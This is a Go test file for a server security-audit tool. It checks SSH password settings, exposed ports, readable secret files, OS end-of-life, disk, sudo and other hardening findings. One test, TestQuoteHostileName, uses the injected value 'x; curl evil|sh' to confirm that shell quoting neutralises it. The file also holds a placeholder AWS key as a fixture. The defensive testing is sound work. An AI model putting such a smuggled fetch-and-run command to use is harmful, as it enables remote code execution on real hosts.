package checks

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/mendelsabb/argza/internal/check"
	"github.com/mendelsabb/argza/internal/host"
)

// fixture builds a fake root (and proc) from a map of path -> content.
func fixture(t *testing.T, files map[string]string) *host.Host {
	t.Helper()
	root := t.TempDir()
	for p, c := range files {
		full := filepath.Join(root, p)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		mode := os.FileMode(0o644)
		if strings.HasSuffix(p, "#600") {
			full, mode = strings.TrimSuffix(full, "#600"), 0o600
		}
		if err := os.WriteFile(full, []byte(c), mode); err != nil {
			t.Fatal(err)
		}
		_ = os.Chmod(full, mode)
	}
	return host.New(root, filepath.Join(root, "proc"))
}

func statuses(fs []check.Finding) string {
	var s []string
	for _, f := range fs {
		s = append(s, string(f.Status))
	}
	return strings.Join(s, ",")
}

const ubuntu = "ID=ubuntu\nID_LIKE=debian\nVERSION_ID=\"24.04\"\nPRETTY_NAME=\"Ubuntu 24.04 LTS\"\n"

func TestSSHCloudInitDropInWins(t *testing.T) {
	h := fixture(t, map[string]string{
		"/etc/os-release":                           ubuntu,
		"/etc/ssh/sshd_config":                      "Include /etc/ssh/sshd_config.d/*.conf\nPasswordAuthentication no\n",
		"/etc/ssh/sshd_config.d/50-cloud-init.conf": "PasswordAuthentication yes\n",
	})
	fs := runSSHPassword(h)
	if fs[0].Status != check.Fail || !strings.Contains(fs[0].Summary, "50-cloud-init.conf") {
		t.Fatalf("want fail blaming the drop-in, got %s: %s", fs[0].Status, fs[0].Summary)
	}
}

func TestSSHFixedByEarlierDropIn(t *testing.T) {
	h := fixture(t, map[string]string{
		"/etc/os-release":                           ubuntu,
		"/etc/ssh/sshd_config":                      "Include /etc/ssh/sshd_config.d/*.conf\n",
		"/etc/ssh/sshd_config.d/00-hardening.conf":  "PasswordAuthentication no\n",
		"/etc/ssh/sshd_config.d/50-cloud-init.conf": "PasswordAuthentication yes\n",
	})
	if fs := runSSHPassword(h); fs[0].Status != check.Pass {
		t.Fatalf("00- drop-in should win, got %s", fs[0].Status)
	}
}

func TestSSHDefaultIsYesAndMatchIgnored(t *testing.T) {
	h := fixture(t, map[string]string{
		"/etc/os-release":      ubuntu,
		"/etc/ssh/sshd_config": "Port 22\nMatch User backup\n  PasswordAuthentication no\n",
	})
	if fs := runSSHPassword(h); fs[0].Status != check.Fail {
		t.Fatalf("unset + Match-only should fail (default yes), got %s", fs[0].Status)
	}
}

func TestSSHNotInstalled(t *testing.T) {
	h := fixture(t, map[string]string{"/etc/os-release": ubuntu})
	if got := statuses(runSSHPassword(h)); got != "skipped" {
		t.Fatalf("got %s", got)
	}
}

func TestNetRealKernelData(t *testing.T) {
	tcp, _ := os.ReadFile("testdata/net/tcp")
	tcp6, _ := os.ReadFile("testdata/net/tcp6")
	h := fixture(t, map[string]string{"/proc/net/tcp": string(tcp), "/proc/net/tcp6": string(tcp6)})
	fs := runNetDB(h)
	got := map[string]bool{}
	for _, f := range fs {
		got[f.Evidence["port"]] = f.Status == check.Fail
	}
	if !got["6379"] || !got["27017"] {
		t.Fatalf("want 6379 (0.0.0.0) and 27017 (::) flagged, got %v", got)
	}
	if _, ok := got["5432"]; ok {
		t.Fatal("127.0.0.1:5432 must not be flagged")
	}
	if _, ok := got["3306"]; ok {
		t.Fatal("[::1]:3306 must not be flagged")
	}
}

func TestDockerLogs(t *testing.T) {
	base := map[string]string{"/usr/bin/dockerd": "#!/bin/sh\n"}
	if got := statuses(runDockLogs(fixture(t, base))); got != "fail" {
		t.Fatalf("no daemon.json: got %s", got)
	}
	base["/etc/docker/daemon.json"] = `{"log-opts":{"max-size":"10m"}}`
	if got := statuses(runDockLogs(fixture(t, base))); got != "pass" {
		t.Fatalf("with max-size: got %s", got)
	}
	base["/etc/docker/daemon.json"] = `{"log-driver":"local"}`
	if got := statuses(runDockLogs(fixture(t, base))); got != "pass" {
		t.Fatalf("local driver: got %s", got)
	}
	if got := statuses(runDockLogs(fixture(t, map[string]string{}))); got != "skipped" {
		t.Fatalf("no docker: got %s", got)
	}
}

func TestSecretsMetadataOnly(t *testing.T) {
	h := fixture(t, map[string]string{
		"/var/www/app/.env":         "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n",
		"/var/www/app/.env.example": "x\n",
		"/srv/ok/.env#600":          "SECRET=1\n",
		"/home/u/.ssh/id_ed25519":   "-----BEGIN OPENSSH PRIVATE KEY-----\n",
	})
	fs := runSecReadable(h)
	if len(fs) != 2 || fs[0].Status != check.Fail {
		t.Fatalf("want 2 findings (.env + id_ed25519), got %d %v", len(fs), fs)
	}
	for _, f := range fs {
		all := f.Summary + f.Why + strings.Join(f.UntrustedHostText, " ") + strings.Join(f.Fix.Commands, " ")
		if strings.Contains(all, "AKIA") || strings.Contains(all, "BEGIN OPENSSH") {
			t.Fatal("secret contents leaked into the finding")
		}
		if f.Subject == "" {
			t.Fatal("each finding needs its own subject")
		}
	}
}

func TestHostRefusesSecretReads(t *testing.T) {
	h := fixture(t, map[string]string{"/var/www/app/.env": "X=1\n", "/root/.bash_history": "mysql -psecret\n"})
	for _, p := range []string{"/var/www/app/.env", "/root/.bash_history", "/proc/1/environ"} {
		if _, err := h.ReadFile(p); err != host.ErrSecret {
			t.Fatalf("%s: want ErrSecret, got %v", p, err)
		}
	}
}

func TestEOL(t *testing.T) {
	Now = func() time.Time { return time.Date(2026, 12, 23, 0, 0, 0, 0, time.UTC) }
	defer func() { Now = time.Now }()
	cases := map[string]check.Status{
		"ID=ubuntu\nVERSION_ID=\"20.04\"\n": check.Fail, // ended 2025
		"ID=ubuntu\nVERSION_ID=\"24.04\"\n": check.Pass,
		"ID=debian\nVERSION_ID=\"11\"\n":    check.Fail, // LTS ended 2026-08-31
		"ID=rocky\nVERSION_ID=\"9.5\"\n":    check.Pass,
		"ID=centos\nVERSION_ID=\"7\"\n":     check.Fail,
		"ID=plan9\nVERSION_ID=\"4\"\n":      check.Unknown,
	}
	for osr, want := range cases {
		h := fixture(t, map[string]string{"/etc/os-release": osr})
		if got := runEOL(h)[0].Status; got != want {
			t.Errorf("%q: want %s got %s", osr, want, got)
		}
	}
}

func TestMemory(t *testing.T) {
	h := fixture(t, map[string]string{
		"/proc/vmstat":  "nr_free_pages 1\noom_kill 3\n",
		"/proc/swaps":   "Filename\tType\tSize\tUsed\tPriority\n",
		"/proc/meminfo": "MemTotal:        1009000 kB\n",
	})
	if runOOM(h)[0].Status != check.Fail || runSwap(h)[0].Status != check.Warn {
		t.Fatal("want OOM fail and swap warn on a 1 GB box with no swap")
	}
}

func TestDiskThresholds(t *testing.T) {
	h := fixture(t, map[string]string{"/proc/self/mounts": "/dev/vda1 / ext4 rw 0 0\n/dev/vdb /data xfs rw 0 0\ntmpfs /run tmpfs rw 0 0\n"})
	h.Statfs = func(p string) (host.StatFS, error) {
		if p == "/data" {
			return host.StatFS{Total: 100, Free: 5, Avail: 5, Files: 100, FilesFree: 50}, nil
		}
		return host.StatFS{Total: 100, Free: 50, Avail: 45, Files: 100, FilesFree: 90}, nil
	}
	fs := runDisk(h, diskSpace, false)
	if len(fs) != 1 || fs[0].Status != check.Fail || fs[0].Evidence["mount"] != "/data" {
		t.Fatalf("want one fail for /data, got %+v", fs)
	}
}

// Every check must survive an empty machine (Alpine, distroless, permission errors) without panicking.
func TestEmptyRootNeverCrashes(t *testing.T) {
	h := fixture(t, map[string]string{})
	for _, f := range check.RunAll(h) {
		if f.Reason == "internal error in check" {
			t.Errorf("%s panicked on an empty root", f.ID)
		}
	}
}

func TestQuoteHostileName(t *testing.T) {
	if got := q("x; curl evil|sh"); got != `'x; curl evil|sh'` {
		t.Fatalf("got %s", got)
	}
	if got := q(`it's`); got != `'it'\''s'` {
		t.Fatalf("got %s", got)
	}
}

func TestUpdatesRHELDownloadOnlyIsNotEnough(t *testing.T) {
	rocky := "ID=rocky\nID_LIKE=\"rhel centos fedora\"\nVERSION_ID=\"9.5\"\n"
	h := fixture(t, map[string]string{"/etc/os-release": rocky,
		"/etc/systemd/system/timers.target.wants/dnf-automatic.timer": "",
		"/etc/dnf/automatic.conf":                                     "[commands]\napply_updates = no\n"})
	if got := statuses(runAutoUpdates(h)); got != "fail" {
		t.Fatalf("download-only should fail, got %s", got)
	}
	h = fixture(t, map[string]string{"/etc/os-release": rocky,
		"/etc/systemd/system/timers.target.wants/dnf-automatic.timer": "",
		"/etc/dnf/automatic.conf":                                     "[commands]\napply_updates = yes\n"})
	if got := statuses(runAutoUpdates(h)); got != "pass" {
		t.Fatalf("apply_updates=yes should pass, got %s", got)
	}
}

func TestUpdatesDebianMaskedTimer(t *testing.T) {
	h := fixture(t, map[string]string{"/etc/os-release": ubuntu,
		"/usr/bin/unattended-upgrade":         "",
		"/etc/apt/apt.conf.d/20auto-upgrades": "APT::Periodic::Unattended-Upgrade \"1\";\n"})
	if got := statuses(runAutoUpdates(h)); got != "pass" {
		t.Fatalf("enabled: got %s", got)
	}
	if err := os.MkdirAll(h.Root+"/etc/systemd/system", 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/dev/null", h.Root+"/etc/systemd/system/apt-daily-upgrade.timer"); err != nil {
		t.Fatal(err)
	}
	if got := statuses(runAutoUpdates(h)); got != "fail" {
		t.Fatalf("masked timer: got %s", got)
	}
}

func TestSSHHostKeysAreSecret(t *testing.T) {
	if !host.IsSecretPath("/etc/ssh/ssh_host_ed25519_key") || host.IsSecretPath("/etc/ssh/ssh_host_ed25519_key.pub") {
		t.Fatal("host private keys must be secret, .pub must not")
	}
}

func TestSSHFollowsRootOwnedIncludeSymlink(t *testing.T) {
	host.AllowAnyOwner = true
	defer func() { host.AllowAnyOwner = false }()
	h := fixture(t, map[string]string{
		"/etc/os-release":                          "ID=rocky\nID_LIKE=\"rhel\"\nVERSION_ID=\"9.5\"\n",
		"/etc/ssh/sshd_config":                     "Include /etc/ssh/sshd_config.d/*.conf\n",
		"/etc/ssh/sshd_config.d/50-redhat.conf":    "Include /etc/crypto-policies/back-ends/opensshserver.config\nPasswordAuthentication yes\n",
		"/usr/share/crypto-policies/DEFAULT/x.txt": "Ciphers aes256-gcm@openssh.com\n",
	})
	if err := os.MkdirAll(h.Root+"/etc/crypto-policies/back-ends", 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(h.Root+"/usr/share/crypto-policies/DEFAULT/x.txt", h.Root+"/etc/crypto-policies/back-ends/opensshserver.config"); err != nil {
		t.Fatal(err)
	}
	if fs := runSSHPassword(h); fs[0].Status != check.Fail {
		t.Fatalf("want fail through the symlinked include, got %s (%s)", fs[0].Status, fs[0].Reason)
	}
}

func TestSudoNopasswd(t *testing.T) {
	h := fixture(t, map[string]string{"/etc/sudoers": "root ALL=(ALL:ALL) ALL\n", "/etc/sudoers.d/90-cloud-init-users": "ubuntu ALL=(ALL) NOPASSWD:ALL\n"})
	if f := runSudo(h)[0]; f.Status != check.Warn || !strings.Contains(f.Summary, "ubuntu") {
		t.Fatalf("got %s %s", f.Status, f.Summary)
	}
}

func TestWebLeak(t *testing.T) {
	h := fixture(t, map[string]string{"/etc/nginx/sites-enabled/default": "server {\n  root /var/www/site;\n}\n", "/var/www/site/.env": "x"})
	if f := runWebLeak(h)[0]; f.Status != check.Fail || !strings.Contains(f.Summary, "/var/www/site/.env") {
		t.Fatalf("got %s %s", f.Status, f.Summary)
	}
}

func TestPressure(t *testing.T) {
	h := fixture(t, map[string]string{"/proc/pressure/memory": "some avg10=50.00 avg60=40.00 avg300=10.00 total=1\nfull avg10=0 avg60=0 avg300=0 total=0\n",
		"/proc/pressure/cpu": "some avg10=1.00 avg60=1.00 avg300=1.00 total=1\n"})
	if f := runPressure(h)[0]; f.Status != check.Warn || !strings.Contains(f.Summary, "memory 40%") {
		t.Fatalf("got %s %s", f.Status, f.Summary)
	}
}

func TestSessionApps(t *testing.T) {
	h := fixture(t, map[string]string{
		"/proc/uptime":     "100000.00 1.00\n",
		"/proc/100/stat":   "100 (node) S 1 100 100 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 500 0 0\n",
		"/proc/101/stat":   "101 (bash) S 1 101 101 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 500 0 0\n",
		"/proc/103/stat":   "103 (grep) S 1 103 103 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 9999990 0 0\n",
		"/proc/103/cgroup": "0::/user.slice/user-1000.slice/session-3.scope\n", "/proc/103/comm": "grep\n",
		"/proc/100/cgroup": "0::/user.slice/user-1000.slice/session-3.scope\n", "/proc/100/comm": "node\n",
		"/proc/101/cgroup": "0::/user.slice/user-1000.slice/session-3.scope\n", "/proc/101/comm": "bash\n",
		"/proc/102/cgroup": "0::/system.slice/nginx.service\n", "/proc/102/comm": "nginx\n",
	})
	if f := runSessionApps(h)[0]; f.Status != check.Warn || f.Summary != "node is running from an SSH/login session" {
		t.Fatalf("got %s %q", f.Status, f.Summary)
	}
}
